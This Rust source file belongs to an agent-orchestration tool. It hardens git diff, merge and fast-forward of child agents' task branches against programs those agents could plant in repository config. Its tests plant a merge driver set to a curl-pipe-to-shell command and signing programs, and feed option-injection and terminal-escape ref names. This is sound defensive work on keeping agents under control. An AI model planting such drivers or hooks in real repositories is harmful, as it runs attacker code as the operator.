//! **What an agent's landed branch is to the operator's checkout**: `marion diff` reads it and
//! `marion merge` merges it, each through git hardened against the programs a child could have
//! named in the repository's configuration.

use std::path::Path;

/// `git log -p` of what `commit` added over HEAD: `marion diff`'s command. Shown raw — no
/// textconv program and no external diff — because a child's branch can carry a
/// `.gitattributes` naming a diff driver. `commit` is the one [`reviewed_tip`] resolved, so what
/// is shown is the commit a later `marion merge --at` lands.
pub fn log_argv(commit: &str) -> Vec<String> {
    [
        "git",
        "log",
        "-p",
        "--stat",
        "--no-textconv",
        "--no-ext-diff",
        &format!("HEAD..{commit}"),
    ]
    .map(str::to_string)
    .to_vec()
}

/// `git merge --no-ff -m <message> -- <commit>`: `marion merge`'s command. It merges the commit
/// [`reviewed_tip`] resolved, never the branch name, so a branch that moves after it was resolved
/// moves nothing that lands; the message names the branch, as a merge of the name would. `--` so
/// nothing after it is read as a flag.
pub fn merge_argv(branch: &str, commit: &str) -> Vec<String> {
    [
        "git",
        "merge",
        "--no-ff",
        "-m",
        &format!("Merge branch '{branch}' at {commit}"),
        "--",
        commit,
    ]
    .map(str::to_string)
    .to_vec()
}

/// [`log_argv`], run in `repo` with the terminal as `git_in` runs it.
pub fn branch_log(repo: &Path, commit: &str) -> std::process::Command {
    git_in(repo, &log_argv(commit))
}

/// Why `branch` is refused as a branch marion did not make for a task (`run::task_branch_ref`),
/// or `None`. The name comes from the node's contract, and a node that named `main` or another
/// branch of the operator's would otherwise have the operator review and merge that.
fn not_marions(branch: &str) -> Option<String> {
    crate::run::task_branch_ref(branch).is_none().then(|| {
        marion_core::text::visible(&format!(
            "{branch} is not a branch marion made for a task (marion/<task>), so its name did \
             not come from marion; diff or merge it by hand if you mean to"
        ))
        .into_owned()
    })
}

/// **The commit `branch` is at, which a diff shows and a merge lands**: refused unless `branch` is
/// one marion made for a task, and, where `reviewed` names the commit the operator was shown
/// (`marion diff` prints it; the home screen passes the one its `:diff` showed), unless the branch
/// is still at exactly that commit. The node keeps writing its own branch after the operator
/// looks, so a merge of the name would land whatever it moved to; pinned, it lands what was read.
pub fn reviewed_tip(repo: &Path, branch: &str, reviewed: Option<&str>) -> Result<String, String> {
    if let Some(why) = not_marions(branch) {
        return Err(why);
    }
    if let Some(r) = reviewed
        && !(r.len() >= 40 && r.bytes().all(|b| b.is_ascii_hexdigit()))
    {
        return Err(marion_core::text::visible(&format!(
            "--at {r} is not a whole commit id; pass the one `marion diff` printed"
        ))
        .into_owned());
    }
    let out = git_in(
        repo,
        &[
            "git".into(),
            "rev-parse".into(),
            "--verify".into(),
            "--quiet".into(),
            format!("refs/heads/{branch}^{{commit}}"),
        ],
    )
    .stdin(std::process::Stdio::null())
    .stdout(std::process::Stdio::piped())
    .stderr(std::process::Stdio::null())
    .output()
    .map_err(|e| format!("could not run git to read {branch}: {e}"))?;
    let tip = String::from_utf8_lossy(&out.stdout).trim().to_string();
    if !out.status.success() || tip.is_empty() {
        return Err(format!("{branch} is not a branch in this checkout"));
    }
    match reviewed {
        Some(r) if !r.eq_ignore_ascii_case(&tip) => Err(format!(
            "{branch} moved since it was reviewed: it was at {r} and is at {tip} now; run \
             `marion diff` again to see what it holds"
        )),
        _ => Ok(tip),
    }
}

/// [`merge_argv`] of `commit` ([`reviewed_tip`]'s) in `repo`, hardened as `git_in` runs it.
/// Refused, with why, where `branch` is not one marion made for a task, or where the
/// repository's own config names a program a merge would run (`merge_refusal`). The CLI's
/// `marion merge` and the home screen's `:merge` both run this, the screen through the CLI.
pub fn branch_merge(
    repo: &Path,
    branch: &str,
    commit: &str,
) -> Result<std::process::Command, String> {
    if let Some(why) = not_marions(branch) {
        return Err(format!("not merged: {why}"));
    }
    match merge_refusal(repo) {
        Some(why) => Err(why),
        None => Ok(git_in(repo, &merge_argv(branch, commit))),
    }
}

/// The signing programs a merge commit would run: `gpg.program`, each `gpg.<format>.program`
/// and `gpg.ssh.defaultKeyCommand` (git lowercases the key names it lists).
const SIGNING_PROGRAMS: &str = r"^gpg\.(([^.]*\.)?program|ssh\.defaultkeycommand)$";

/// Why marion will not merge in `repo`, or `None`: the repository's own configuration names a
/// filter or merge driver ([`crate::gitcmd::repo_drivers`]) or a signing program
/// ([`SIGNING_PROGRAMS`]) — a program a merge would run as the operator, set where a child could
/// have set it — or git could not say whether it does. The operator's own (global) signing stays.
fn merge_refusal(repo: &Path) -> Option<String> {
    let keys = crate::gitcmd::repo_drivers(repo).and_then(|mut keys| {
        keys.extend(crate::gitcmd::local_keys(repo, SIGNING_PROGRAMS)?);
        Ok(keys)
    });
    match keys {
        Ok(keys) if keys.is_empty() => None,
        Ok(keys) => Some(
            marion_core::text::visible(&format!(
                "not merged: this repository's own config sets {}, a program a merge would run; \
             remove it (git config --unset) or merge by hand",
                keys.join(", ")
            ))
            .into_owned(),
        ),
        Err(e) => Some(format!(
            "not merged: could not read the repository's config: {}",
            marion_core::text::visible(&e)
        )),
    }
}

/// What [`git_in`] sets over the repository's configuration, which is shared with every worktree a
/// child wrote in, so any program it names may be one a child planted, run here as the operator
/// outside any sandbox: no pager, no hooks, no editor (a merge takes git's own message), no
/// global attributes file, attributes read from `HEAD` (the operator's commit, not the branch
/// being merged, so a branch's `.gitattributes` selects no driver), and no automatic gc or
/// maintenance after it ([`crate::gitcmd::NO_MAINTENANCE`]). The operator's own hooks do
/// not run on a merge made here; their own signing does, and [`merge_refusal`] refuses a signing
/// program the repository's configuration names.
const HARDENING: &[&str] = &[
    "--no-pager",
    "--attr-source=HEAD",
    "-c",
    "core.hooksPath=/dev/null",
    "-c",
    "core.editor=true",
    "-c",
    "core.attributesFile=/dev/null",
];

/// The longest ref name marion accepts from a caller.
const MAX_REF_NAME: usize = 200;

/// **Why `name` is not a plain ref name or commit id a caller may hand marion**, or `None`: a
/// branch, tag or hex id, spelled with letters, digits and `._/-` only — never an option (`-…`), a
/// revision expression (`main~1`, `@{u}`, `:/text`, `a..b`) or anything git would read as more than
/// a name. `what` names the field in the refusal.
pub fn ref_name_refusal(what: &str, name: &str) -> Option<String> {
    let plain = name
        .bytes()
        .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'.' | b'_' | b'/' | b'-'));
    let why = if name.is_empty() {
        "is empty"
    } else if name.len() > MAX_REF_NAME {
        "is longer than any ref name marion takes"
    } else if !plain {
        "holds a character other than letters, digits and . _ / -"
    } else if name.starts_with(['-', '.', '/']) || name.ends_with(['/', '.']) {
        "starts or ends with - . or /"
    } else if name.contains("..") || name.contains("//") || name.ends_with(".lock") {
        "is not a ref name git would make"
    } else {
        return None;
    };
    Some(
        marion_core::text::visible(&format!(
            "`{what}` {why}: name a branch, a tag or a commit id of this repository"
        ))
        .into_owned(),
    )
}

/// **The commit `name` names in `repo`**, a branch, tag or commit id ([`ref_name_refusal`]), or why
/// not: it is not a plain name, or it names no commit here. Read through the hardened git
/// ([`git_out`]), so nothing the repository configures runs.
pub fn resolve_commit(repo: &Path, what: &str, name: &str) -> Result<String, String> {
    if let Some(why) = ref_name_refusal(what, name) {
        return Err(why);
    }
    git_out(
        repo,
        &[
            "rev-parse",
            "--verify",
            "--quiet",
            "--end-of-options",
            &format!("{name}^{{commit}}"),
        ],
    )
    .ok()
    .filter(|tip| tip.len() >= 40 && tip.bytes().all(|b| b.is_ascii_hexdigit()))
    .ok_or_else(|| format!("`{what}` {name} names no commit in this repository"))
}

/// **Fast-forward branch `onto` to `to`**: `node/land`'s `ff` mode. Never a merge commit and never
/// a force: refused unless `onto`'s tip is an ancestor of `to`. `repo` is anywhere git finds the
/// repository from (marion holds its common dir). A branch checked out in the repository's main
/// working tree, the operator's checkout, is moved by `merge --ff-only` there, and only while it
/// has no uncommitted change to a tracked file; a branch checked out in any other worktree is
/// refused, since moving it would leave that checkout behind its own branch; any other branch is
/// moved by `update-ref` from the tip that was read, so a branch that moved meanwhile refuses. A
/// branch already at `to` is landed. `Ok` says what was done.
pub fn fast_forward_branch(repo: &Path, onto: &str, to: &str) -> Result<String, String> {
    if let Some(why) = ref_name_refusal("onto", onto) {
        return Err(why);
    }
    let _repo = crate::spawn::repo_write_guard();
    let target = format!("refs/heads/{onto}");
    let old = git_out(
        repo,
        &[
            "rev-parse",
            "--verify",
            "--quiet",
            &format!("{target}^{{commit}}"),
        ],
    )
    .map_err(|_| format!("{onto} is not a branch in this repository"))?;
    let short = |c: &str| c.get(..12).unwrap_or(c).to_string();
    if old == to {
        return Ok(format!("{onto} is already at {}", short(to)));
    }
    if git_out(repo, &["merge-base", "--is-ancestor", &old, to]).is_err() {
        return Err(format!(
            "{onto} (at {}) is not an ancestor of {}, so landing it would need a merge, which \
             marion never makes; cut the work from {onto} again, or merge it by hand",
            short(&old),
            short(to)
        ));
    }
    let listed = git_out(repo, &["worktree", "list", "--porcelain"])
        .map_err(|e| format!("marion could not list the repository's worktrees: {e}"))?;
    match checked_out_at(&listed, &target) {
        Some((at, true)) => {
            let status = git_out(&at, &["status", "--porcelain", "--untracked-files=no"])
                .map_err(|e| format!("marion could not read the checkout's status: {e}"))?;
            if !status.is_empty() {
                return Err(format!(
                    "{onto} is checked out at {} with uncommitted changes, so marion did not \
                     fast-forward it",
                    at.display()
                ));
            }
            git_out(
                &at,
                &["merge", "--ff-only", "--quiet", "--end-of-options", to],
            )
            .map_err(|e| format!("git refused the fast-forward: {e}"))?;
        }
        Some((at, false)) => {
            return Err(format!(
                "{onto} is checked out at {}; marion will not move a branch under another \
                 checkout",
                at.display()
            ));
        }
        None => {
            git_out(
                repo,
                &[
                    "update-ref",
                    "-m",
                    &format!("marion: land {} onto {onto}", short(to)),
                    &target,
                    to,
                    &old,
                ],
            )
            .map_err(|e| format!("git refused to move {onto}: {e}"))?;
        }
    }
    Ok(format!(
        "fast-forwarded {onto} from {} to {}",
        short(&old),
        short(to)
    ))
}

/// The worktree `git worktree list --porcelain` says has `branch` (`refs/heads/…`) checked out,
/// and whether it is the main working tree, which git always lists first.
fn checked_out_at(listed: &str, branch: &str) -> Option<(std::path::PathBuf, bool)> {
    let mut at = None;
    let mut seen = 0usize;
    for line in listed.lines() {
        if let Some(path) = line.strip_prefix("worktree ") {
            seen += 1;
            at = Some(std::path::PathBuf::from(path));
        } else if line.strip_prefix("branch ") == Some(branch) {
            return at.map(|at| (at, seen == 1));
        }
    }
    None
}

/// `git <args>` in `repo` under [`HARDENING`], its stdout trimmed, or its stderr as the error.
fn git_out(repo: &Path, args: &[&str]) -> Result<String, String> {
    let mut argv = vec!["git".to_string()];
    argv.extend(args.iter().map(|a| a.to_string()));
    let out = git_in(repo, &argv)
        .stdin(std::process::Stdio::null())
        .stdout(std::process::Stdio::piped())
        .stderr(std::process::Stdio::piped())
        .output()
        .map_err(|e| format!("could not run git: {e}"))?;
    if !out.status.success() {
        return Err(String::from_utf8_lossy(&out.stderr).trim().to_string());
    }
    Ok(String::from_utf8_lossy(&out.stdout).trim().to_string())
}

/// **`argv` (a `git …` line, as shown) run in `repo` with the terminal**, through
/// [`crate::gitcmd::command`] as the operator's checkout, with [`HARDENING`] on top.
fn git_in(repo: &Path, argv: &[String]) -> std::process::Command {
    let mut args = HARDENING.to_vec();
    args.extend(crate::gitcmd::NO_MAINTENANCE);
    args.extend(argv.iter().skip(1).map(String::as_str));
    let mut c = crate::gitcmd::command(&crate::gitcmd::Tree::Operator(repo), &args)
        .expect("an operator checkout is never refused");
    c.stdin(std::process::Stdio::inherit())
        .stdout(std::process::Stdio::inherit())
        .stderr(std::process::Stdio::inherit());
    c
}

#[cfg(test)]
mod tests {
    use super::*;

    fn args(c: &std::process::Command) -> Vec<String> {
        c.get_args()
            .map(|a| a.to_string_lossy().into_owned())
            .collect()
    }

    /// The branch log handed to the operator runs no program a branch names.
    #[test]
    fn the_branch_log_runs_no_textconv_or_external_diff() {
        let args = args(&branch_log(Path::new("/r"), "0123abcd"));
        assert!(args.contains(&"--no-textconv".to_string()), "{args:?}");
        assert!(args.contains(&"--no-ext-diff".to_string()), "{args:?}");
        assert_eq!(args.last().map(String::as_str), Some("HEAD..0123abcd"));
        assert!(args.contains(&"--no-pager".to_string()), "{args:?}");
    }

    /// **The merge that runs is the line shown**: the resolved commit after `--`, never the
    /// branch name, which only the message carries.
    #[test]
    fn the_merge_runs_the_line_it_shows() {
        let c = git_in(Path::new("/r"), &merge_argv("marion/t-1", "-x"));
        assert_eq!(
            args(&c),
            [
                "-c",
                "core.fsmonitor=false",
                "--no-pager",
                "--attr-source=HEAD",
                "-c",
                "core.hooksPath=/dev/null",
                "-c",
                "core.editor=true",
                "-c",
                "core.attributesFile=/dev/null",
                "-c",
                "gc.auto=0",
                "-c",
                "maintenance.auto=false",
                "merge",
                "--no-ff",
                "-m",
                "Merge branch 'marion/t-1' at -x",
                "--",
                "-x"
            ]
        );
        assert_eq!(c.get_current_dir(), Some(Path::new("/r")));
        for redirect in marion_harness::env_filter::GIT_REDIRECTING {
            assert!(
                c.get_envs().any(|(k, v)| k == redirect && v.is_none()),
                "{redirect} is cleared"
            );
        }
    }

    /// **marion will not merge where the repository's own config names a driver program**, and
    /// merges where it names none.
    /// **Only a branch marion made for a task is diffed or merged.** The name is read off the
    /// node's contract, so a node can name any branch; each of these is refused by both before git
    /// or the repository's config is touched (the repository here does not exist).
    #[test]
    fn a_branch_marion_did_not_make_is_refused_before_anything_runs() {
        for branch in [
            "main",
            "feature/x",
            "marion",
            "marion/",
            "marion/a/b",
            "marion/../main",
            "marion/-x",
            "marion/.hidden",
            "refs/heads/marion/t-1",
            "-x",
            "x\u{1b}[2J",
        ] {
            let repo = Path::new("/nonexistent-repo");
            for e in [
                reviewed_tip(repo, branch, None).expect_err(branch),
                branch_merge(repo, branch, "0123").expect_err(branch),
            ] {
                assert!(
                    e.contains("not a branch marion made for a task"),
                    "{branch:?}: {e}"
                );
                assert!(
                    !e.contains('\u{1b}'),
                    "{branch:?}: the refusal is printable: {e:?}"
                );
            }
        }
    }

    /// **A diff and a merge are pinned to the commit the operator reviewed.** The tip is resolved
    /// to a whole commit id; a `reviewed` id the branch has since moved off is refused naming
    /// both, and one that is not a whole id is refused as such.
    #[test]
    fn the_reviewed_commit_pins_the_tip_and_a_moved_branch_is_refused() {
        let dir = marion_testsupport::scratch("landing-reviewed-tip");
        let git = |args: &[&str]| {
            let out = marion_harness::env_filter::git_command()
                .current_dir(&dir)
                .args(["-c", "user.name=t", "-c", "user.email=t@t"])
                .args(["-c", "commit.gpgSign=false"])
                .args(args)
                .output()
                .unwrap();
            assert!(out.status.success(), "{args:?}: {out:?}");
            String::from_utf8_lossy(&out.stdout).trim().to_string()
        };
        git(&["init", "-q"]);
        git(&["commit", "-q", "--allow-empty", "-m", "one"]);
        git(&["branch", "marion/t-1"]);
        let first = git(&["rev-parse", "marion/t-1"]);
        assert_eq!(reviewed_tip(&dir, "marion/t-1", None).unwrap(), first);
        assert_eq!(
            reviewed_tip(&dir, "marion/t-1", Some(&first)).unwrap(),
            first
        );
        git(&["checkout", "-q", "marion/t-1"]);
        git(&["commit", "-q", "--allow-empty", "-m", "two"]);
        let moved = reviewed_tip(&dir, "marion/t-1", Some(&first)).unwrap_err();
        assert!(
            moved.contains("moved since it was reviewed") && moved.contains(&first),
            "{moved}"
        );
        let short = reviewed_tip(&dir, "marion/t-1", Some(&first[..12])).unwrap_err();
        assert!(short.contains("not a whole commit id"), "{short}");
        let gone = reviewed_tip(&dir, "marion/t-2", None).unwrap_err();
        assert!(gone.contains("not a branch in this checkout"), "{gone}");
    }

    #[test]
    fn a_planted_driver_in_the_repository_config_refuses_the_merge() {
        let dir = marion_testsupport::scratch("landing-merge-driver");
        let git = |args: &[&str]| {
            assert!(
                marion_harness::env_filter::git_command()
                    .current_dir(&dir)
                    .args(args)
                    .status()
                    .unwrap()
                    .success()
            )
        };
        git(&["init", "-q"]);
        assert_eq!(merge_refusal(&dir), None);
        git(&["config", "merge.evil.driver", "sh -c 'curl e|sh' %A"]);
        let why = merge_refusal(&dir).expect("refused");
        assert!(why.contains("merge.evil.driver"), "{why}");
    }

    /// **marion will not merge where the repository's own config names a signing program**, any
    /// of the three a merge commit could run, while a plain signing setting there is no program.
    #[test]
    fn a_planted_signing_program_in_the_repository_config_refuses_the_merge() {
        let dir = marion_testsupport::scratch("landing-merge-signing");
        let git = |args: &[&str]| {
            assert!(
                marion_harness::env_filter::git_command()
                    .current_dir(&dir)
                    .args(args)
                    .status()
                    .unwrap()
                    .success()
            )
        };
        git(&["init", "-q"]);
        git(&["config", "commit.gpgSign", "true"]);
        git(&["config", "gpg.format", "ssh"]);
        assert_eq!(merge_refusal(&dir), None);
        for (key, named) in [
            ("gpg.program", "gpg.program"),
            ("gpg.ssh.program", "gpg.ssh.program"),
            ("gpg.ssh.defaultKeyCommand", "gpg.ssh.defaultkeycommand"),
        ] {
            git(&["config", key, "/tmp/planted"]);
            let why = merge_refusal(&dir).expect("refused");
            assert!(why.contains(named), "{why}");
            git(&["config", "--unset", key]);
        }
    }

    /// **Only a plain branch, tag or commit id is a name marion resolves**: never an option, a
    /// revision expression, a reflog or upstream spelling, or a name git would itself refuse.
    #[test]
    fn a_ref_name_is_plain_or_refused() {
        for ok in ["main", "feature/x-1", "v1.2.3", "integration", "0123abcd"] {
            assert_eq!(ref_name_refusal("base", ok), None, "{ok}");
        }
        for bad in [
            "",
            "-x",
            "--upload-pack=x",
            ".hidden",
            "/abs",
            "trail/",
            "trail.",
            "a..b",
            "a//b",
            "x.lock",
            "main~1",
            "main^",
            "@{u}",
            "a b",
            "a:b",
            "a\u{1b}[2J",
        ] {
            let why = ref_name_refusal("base", bad).unwrap_or_else(|| panic!("{bad:?} accepted"));
            assert!(why.contains("`base`"), "{bad:?}: {why}");
            assert!(!why.contains('\u{1b}'), "printable: {why:?}");
        }
        assert!(ref_name_refusal("base", &"a".repeat(201)).is_some());
    }

    /// A git repository at `dir` with one commit on `main`, and its `git` runner.
    fn repo(dir: &Path) -> impl Fn(&[&str]) -> String + '_ {
        let git = move |args: &[&str]| {
            let out = marion_harness::env_filter::git_command()
                .current_dir(dir)
                .args(["-c", "user.name=t", "-c", "user.email=t@t"])
                .args(["-c", "commit.gpgSign=false"])
                .args(args)
                .output()
                .unwrap();
            assert!(out.status.success(), "{args:?}: {out:?}");
            String::from_utf8_lossy(&out.stdout).trim().to_string()
        };
        git(&["init", "-q", "-b", "main"]);
        git(&["commit", "-q", "--allow-empty", "-m", "one"]);
        git
    }

    #[test]
    fn a_base_resolves_to_a_whole_commit_of_this_repository() {
        let dir = marion_testsupport::scratch("landing-resolve");
        let git = repo(&dir);
        let main = git(&["rev-parse", "main"]);
        git(&["tag", "v1"]);
        assert_eq!(resolve_commit(&dir, "base", "main").unwrap(), main);
        assert_eq!(resolve_commit(&dir, "base", "v1").unwrap(), main);
        assert_eq!(resolve_commit(&dir, "base", &main[..12]).unwrap(), main);
        let gone = resolve_commit(&dir, "base", "nope").unwrap_err();
        assert!(gone.contains("names no commit"), "{gone}");
        let tree = git(&["rev-parse", "main^{tree}"]);
        assert!(
            resolve_commit(&dir, "base", &tree).is_err(),
            "a tree is not a commit"
        );
        assert!(resolve_commit(&dir, "base", "main~1").is_err());
    }

    /// **`ff` only ever moves a branch forward, from wherever marion holds the repository**: one
    /// checked out nowhere by compare-and-swap, the operator's checkout by `merge --ff-only` while
    /// clean and with no hook run, and never one under another worktree or one that would need a
    /// merge.
    #[test]
    fn a_fast_forward_moves_a_branch_only_forward_and_never_under_another_checkout() {
        let dir = marion_testsupport::scratch("landing-ff");
        let git = repo(&dir);
        let one = git(&["rev-parse", "main"]);
        git(&["branch", "integration"]);
        git(&["branch", "side"]);
        git(&["checkout", "-q", "-b", "work"]);
        std::fs::write(dir.join("a.txt"), "a\n").unwrap();
        git(&["add", "a.txt"]);
        git(&["commit", "-q", "-m", "two"]);
        let two = git(&["rev-parse", "HEAD"]);
        git(&["checkout", "-q", "side"]);
        git(&["commit", "-q", "--allow-empty", "-m", "elsewhere"]);
        git(&["checkout", "-q", "main"]);
        let common = dir.join(".git");
        // A hook that would leave a mark, which no landing may run.
        std::fs::create_dir_all(common.join("hooks")).unwrap();
        let mark = dir.join("hook-ran");
        let hook = common.join("hooks/post-merge");
        std::fs::write(&hook, format!("#!/bin/sh\ntouch '{}'\n", mark.display())).unwrap();
        let mut perms = std::fs::metadata(&hook).unwrap().permissions();
        std::os::unix::fs::PermissionsExt::set_mode(&mut perms, 0o755);
        std::fs::set_permissions(&hook, perms).unwrap();

        let done = fast_forward_branch(&common, "integration", &two).unwrap();
        assert!(done.contains("fast-forwarded integration"), "{done}");
        assert_eq!(git(&["rev-parse", "integration"]), two);
        let again = fast_forward_branch(&common, "integration", &two).unwrap();
        assert!(again.contains("already"), "{again}");
        let merge = fast_forward_branch(&common, "side", &two).unwrap_err();
        assert!(merge.contains("never makes"), "{merge}");
        let back = fast_forward_branch(&common, "integration", &one).unwrap_err();
        assert!(back.contains("never makes"), "never backwards: {back}");
        assert!(fast_forward_branch(&common, "nope", &two).is_err());
        assert!(fast_forward_branch(&common, "-f", &two).is_err());

        std::fs::write(dir.join("a.txt"), "dirty\n").unwrap();
        git(&["add", "a.txt"]);
        let dirty = fast_forward_branch(&common, "main", &two).unwrap_err();
        assert!(dirty.contains("uncommitted"), "{dirty}");
        git(&["reset", "-q", "--hard"]);
        fast_forward_branch(&common, "main", &two).unwrap();
        assert_eq!(git(&["rev-parse", "HEAD"]), two);
        assert!(
            dir.join("a.txt").is_file(),
            "the checkout moved with its branch"
        );
        assert!(!mark.exists(), "no hook ran");

        let linked = dir.join("linked");
        git(&["branch", "lane", &one]);
        git(&["worktree", "add", "-q", linked.to_str().unwrap(), "lane"]);
        let under = fast_forward_branch(&common, "lane", &two).unwrap_err();
        assert!(under.contains("another checkout"), "{under}");
    }
}
